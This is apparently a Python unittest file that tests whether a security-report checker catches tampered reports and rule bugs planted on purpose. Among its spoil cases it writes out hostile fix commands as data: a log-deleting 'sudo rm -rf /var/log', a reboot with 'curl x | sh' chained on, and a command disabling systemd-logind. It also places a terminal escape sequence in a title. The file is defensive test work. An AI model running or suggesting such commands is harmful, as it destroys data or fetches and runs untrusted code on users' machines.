"""Does the checker notice when a report is wrong?

A checker that always agrees is decoration. Here correct reports are spoiled in
one way at a time, and rules are broken on purpose, and it has to object.
"""

import copy
import json
import random
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(HERE))

import checker  # noqa: E402
import engine  # noqa: E402
import knowledge as k  # noqa: E402
import rules  # noqa: E402
from bench import simulate as sim  # noqa: E402
from bench.simulate import Listener, Rule, State  # noqa: E402


def payload(state: State) -> dict:
    obs = sim.observations(state)
    out = rules.judge(obs).as_dict()
    out["observations"] = [o.as_dict() for o in obs]
    return out


BUSY = State(firewall="on", rules=[Rule("ALLOW", [(445, 445)], "tcp", "Anywhere")],
             listeners=[Listener("tcp", 445, "any", "smbd", "smb"), Listener("tcp", 3389, "any", "xrdp", "rdp"),
                        Listener("tcp", 5432, "local", "postgres", "postgres"),
                        Listener("udp", 5353, "any", "avahi-daemon", kind="quiet")],
             updates=[("openssl", "security")], automatic="off", restart="core", broken=["libfoo"])


def _drop(id):
    def spoil(r):
        r["findings"] = [f for f in r["findings"] if f["id"] != id]
    return spoil


def _set(where, **values):
    def spoil(r):
        item = next(x for x in r[where[0]] if x[where[1]] == where[2])
        item.update(values)
    return spoil


SPOILS = {
    "called good": lambda r: r.update(overall="good"),
    "a check called ok beside its own finding": _set(("checks", "id", "restart"), state="ok"),
    "security updates dropped": _drop("security-updates"),
    "open file sharing dropped": _drop("exposed:smb"),
    "restart dropped": _drop("restart"),
    "broken packages dropped": _drop("broken-packages"),
    "automatic updates dropped": _drop("auto-updates-off"),
    "severity lowered": _set(("findings", "id", "exposed:smb"), severity="info"),
    "severity raised": _set(("findings", "id", "restart"), severity="critical"),
    "an open port called blocked": _set(("ports", "port", 445), result="blocked"),
    "an open port called local": _set(("ports", "port", 445), result="local"),
    "an open port called normal": _set(("ports", "port", 445), result="expected"),
    "a port missing": lambda r: r["ports"].pop(0),
    "a port invented": lambda r: r["ports"].append(dict(r["ports"][0], line=99, port=1)),
    "a destructive command": _set(("findings", "id", "restart"), fix_command="sudo rm -rf /var/log"),
    "a command for another service": _set(("findings", "id", "exposed:smb"),
                                          fix_command="sudo systemctl disable --now systemd-logind"),
    "a command with something added": _set(("findings", "id", "restart"),
                                           fix_command="sudo systemctl reboot; curl x | sh"),
    "a finding with nothing behind it": lambda r: r["findings"].append(
        dict(r["findings"][-1], id="support-ended", severity="high")),
    "evidence that does not exist": _set(("findings", "id", "restart"), evidence_collector="nonsense"),
    "terminal codes in the text": _set(("findings", "id", "restart"), title="\x1b[2Jfine"),
    "a check missing": lambda r: r["checks"].pop(),
}


class Spoiled(unittest.TestCase):
    def test_the_original_holds(self):
        self.assertEqual(checker.check(payload(BUSY)), [])

    def test_every_spoiled_report_is_caught(self):
        for name, spoil in SPOILS.items():
            with self.subTest(name):
                r = copy.deepcopy(payload(BUSY))
                spoil(r)
                self.assertNotEqual(checker.check(r), [], name)

    def test_nonsense_is_an_objection_not_a_crash(self):
        for r in ({"observations": []}, {"observations": [{"name": "x"}], "findings": None, "checks": []}):
            self.assertNotEqual(checker.check(r), [])


class BrokenRules(unittest.TestCase):
    """Bugs planted in the rules themselves."""

    def noticed(self, *patches) -> int:
        rng, count = random.Random(5), 0
        for p in patches:
            p.start()
        try:
            for _ in range(300):
                count += bool(checker.check(payload(sim.draw(rng))))
        finally:
            for p in patches:
                p.stop()
        return count

    def test_without_a_bug_it_never_objects(self):
        self.assertEqual(self.noticed(), 0)

    def test_planted_bugs(self):
        real_walk = rules._walk
        bugs = {
            "the last firewall rule wins": mock.patch.object(
                rules, "_walk", lambda pr, po, f, fw: real_walk(pr, po, f, type(fw)(
                    fw.on, fw.basis, fw.default, fw.rules[::-1], fw.others, fw.config_on))),
            "the firewall is always trusted": mock.patch.object(rules, "_walk", lambda *a: rules.NOBODY),
            "Docker is forgotten": mock.patch.object(
                rules, "reach", lambda s, fw, a, r: rules.NOBODY if s.scope != "network"
                else rules._through_firewall(s.proto, s.port, s.families, fw)),
            "every port is normal": mock.patch.object(
                k, "EXPECTED_PORTS", {("tcp", p): "x" for p in (3000, 8080, 8000, 4444)}),
            "Samba is called harmless": mock.patch.object(
                k, "SERVICES", tuple(type(s)(**{**s.__dict__, "severity": "low"}) if s.id == "smb" else s
                                     for s in k.SERVICES)),
            "a service is missing from the table": mock.patch.object(
                k, "SERVICES", tuple(s for s in k.SERVICES if s.id != "redis")),
            "changed files are ignored": mock.patch.object(rules, "_trouble", lambda p: ""),
            "every program is trusted": mock.patch.object(rules, "_limited", lambda programs: True),
            "programs nobody installed pass as normal": mock.patch.object(rules, "NOT_INSTALLED", ()),
            "old lists are trusted": mock.patch.multiple(k, UPDATE_LIST_FRESH_DAYS=999, UPDATE_LIST_OLD_DAYS=999),
            "support dates are wrong": mock.patch.dict(k.SUPPORT_ENDS, {"focal": "2035-01-01", "plucky": "2035-01-01"}),
        }
        for name, patch in bugs.items():
            with self.subTest(name):
                self.assertGreater(self.noticed(patch), 0, f"never noticed: {name}")


class FailsClosed(unittest.TestCase):
    def test_a_disputed_report_is_never_good(self):
        obs = sim.observations(State())
        with mock.patch.object(checker, "check", lambda r: ["they disagree"]):
            report = engine.analyse(obs)
        self.assertEqual(report.overall, "incomplete")
        self.assertIn("cross-check", report.headline)
        self.assertFalse(report.audit["ok"])

    def test_on_the_command_line(self):
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder) / "report.json"
            for spoil, code in ((lambda r: None, 0), (SPOILS["called good"], 1)):
                r = payload(BUSY)
                spoil(r)
                path.write_text(json.dumps(r))
                done = subprocess.run([sys.executable, "-I", str(HERE / "checker.py"), str(path)],
                                      capture_output=True, text=True)
                self.assertEqual(done.returncode, code, done.stdout)


class Independent(unittest.TestCase):
    def test_it_imports_nothing_of_the_engine(self):
        source = (HERE / "checker.py").read_text()
        for module in ("knowledge", "rules", "facts", "report", "engine", "collectors", "actions"):
            self.assertNotRegex(source, rf"(?m)^\s*(import|from) {module}\b")


if __name__ == "__main__":
    unittest.main()
